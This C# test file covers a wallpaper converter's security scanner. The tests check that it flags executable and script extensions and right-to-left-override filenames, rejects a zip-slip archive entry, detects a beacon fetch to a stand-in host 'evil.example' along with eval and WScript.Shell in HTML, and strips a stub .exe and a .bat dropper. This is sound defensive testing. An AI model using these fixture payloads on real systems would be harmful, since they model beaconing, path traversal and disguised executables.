using System.IO.Compression;
using WE2Lively.Core.Converters;
using WE2Lively.Core.Models;
using WE2Lively.Core.Security;
using Xunit;

namespace WE2Lively.Tests;

public sealed class SecurityScannerTests
{
    [Theory]
    [InlineData("payload.exe", true)]
    [InlineData("helper.dll", true)]
    [InlineData("autorun.bat", true)]
    [InlineData("runner.cmd", true)]
    [InlineData("dropper.ps1", true)]
    [InlineData("script.vbs", true)]
    [InlineData("phish.hta", true)]
    [InlineData("setup.msi", true)]
    [InlineData("screen.scr", true)]
    [InlineData("trick.lnk", true)]
    [InlineData("photo_\u202Egpj.exe", true)]
    [InlineData("photo_\u202Egpj.txt", true)]
    [InlineData("index.html", false)]
    [InlineData("background.mp4", false)]
    [InlineData("scene.pkg", false)]
    [InlineData("soundtrack.mp3", false)]
    public void IsDangerousFile_FlagsExecutablesScriptsAndRtlo(string fileName, bool expected)
    {
        Assert.Equal(expected, SecurityScanner.IsDangerousFile(fileName));
    }

    [Fact]
    public void ValidateZipArchive_RejectsZipSlipTraversal()
    {
        using var dir = new TempDir();
        string zipPath = Path.Combine(dir.Path, "evil.zip");

        using (var zip = ZipFile.Open(zipPath, ZipArchiveMode.Create))
        {
            var entry = zip.CreateEntry("../../evil.txt");
            using var writer = new StreamWriter(entry.Open());
            writer.Write("owned");
        }

        Assert.ThrowsAny<Exception>(() => SecurityScanner.ValidateZipArchive(zipPath));
        Assert.ThrowsAny<Exception>(() => WallpaperConverter.Inspect(zipPath));
    }

    [Fact]
    public void ScanDirectory_IgnoresBenignXmlNamespaces()
    {
        using var dir = new TempDir();
        string json = """{ "title": "Clean SVG Web", "type": "web", "file": "index.html" }""";
        File.WriteAllText(Path.Combine(dir.Path, "project.json"), json);
        File.WriteAllText(Path.Combine(dir.Path, "index.html"), """
            <!doctype html>
            <html>
              <body>
                <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"></svg>
              </body>
            </html>
            """);

        var project = WeProject.Parse(json);
        var report = SecurityScanner.ScanDirectory(dir.Path, project);

        Assert.Empty(report.Findings);
        Assert.False(report.HasWarnings);
        Assert.False(report.HasHighRisk);
    }

    [Fact]
    public void ScanDirectory_FlagsExternalUrlsEvalAndWindowsScriptHost()
    {
        using var dir = new TempDir();
        string json = """{ "title": "Suspect Web", "type": "web", "file": "index.html" }""";
        File.WriteAllText(Path.Combine(dir.Path, "project.json"), json);
        File.WriteAllText(Path.Combine(dir.Path, "index.html"), """
            <!doctype html>
            <html>
              <script>
                fetch("https://evil.example/beacon");
                eval("console.log(1)");
                const sh = new ActiveXObject("WScript.Shell");
              </script>
            </html>
            """);

        var project = WeProject.Parse(json);
        var report = SecurityScanner.ScanDirectory(dir.Path, project);

        Assert.True(report.HasWarnings);
        Assert.True(report.HasHighRisk);
        Assert.True(report.Findings.Count >= 3);
    }

    [Fact]
    public void Convert_WebWallpaperStripsDangerousFilesAndReportsFindings()
    {
        using var dir = new TempDir();
        string srcDir = Path.Combine(dir.Path, "input");
        Directory.CreateDirectory(srcDir);

        File.WriteAllText(Path.Combine(srcDir, "project.json"),
            """{ "title": "Safe Assets Demo", "type": "web", "file": "index.html" }""");
        File.WriteAllText(Path.Combine(srcDir, "index.html"), "<html><body><h1>Hello</h1></body></html>");
        File.WriteAllBytes(Path.Combine(srcDir, "trojan.exe"), [0x4D, 0x5A, 0x90, 0x00]);
        File.WriteAllText(Path.Combine(srcDir, "dropper.bat"), "@echo off\r\ncalc.exe");

        string outZip = Path.Combine(dir.Path, "out_Lively.zip");
        var result = WallpaperConverter.Convert(new ConversionOptions
        {
            InputPath = srcDir,
            OutputZipPath = outZip
        });

        Assert.True(result.Success);
        Assert.True(result.Security.HasHighRisk);
        Assert.Equal(2, result.Security.BlockedFiles.Count);
        Assert.Contains(result.Warnings, w => w.Contains("[SECURITY]", StringComparison.Ordinal));
        Assert.True(File.Exists(outZip));

        using var outArchive = ZipFile.OpenRead(outZip);
        var entryNames = outArchive.Entries.Select(e => e.FullName).ToList();
        Assert.Contains("index.html", entryNames);
        Assert.DoesNotContain(entryNames, n => n.EndsWith(".exe", StringComparison.OrdinalIgnoreCase));
        Assert.DoesNotContain(entryNames, n => n.EndsWith(".bat", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void Convert_ApplicationWallpaperIsBlockedWithSecurityFindings()
    {
        using var dir = new TempDir();
        string srcDir = Path.Combine(dir.Path, "app_input");
        Directory.CreateDirectory(srcDir);

        File.WriteAllText(Path.Combine(srcDir, "project.json"),
            """{ "title": "Malicious App", "type": "application", "file": "app.exe" }""");
        File.WriteAllBytes(Path.Combine(srcDir, "app.exe"), [0x4D, 0x5A, 0x90, 0x00]);

        string outZip = Path.Combine(dir.Path, "blocked_Lively.zip");
        var result = WallpaperConverter.Convert(new ConversionOptions
        {
            InputPath = srcDir,
            OutputZipPath = outZip
        });

        Assert.False(result.Success);
        Assert.True(result.Security.HasHighRisk);
        Assert.False(File.Exists(outZip));
        Assert.Contains("Blocked", result.ErrorMessage ?? string.Empty, StringComparison.OrdinalIgnoreCase);
    }

    private sealed class TempDir : IDisposable
    {
        public string Path { get; }

        public TempDir()
        {
            Path = System.IO.Path.Combine(System.IO.Path.GetTempPath(), "we2lively_sec_test_" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(Path);
        }

        public void Dispose()
        {
            try { Directory.Delete(Path, recursive: true); } catch { }
        }
    }
}
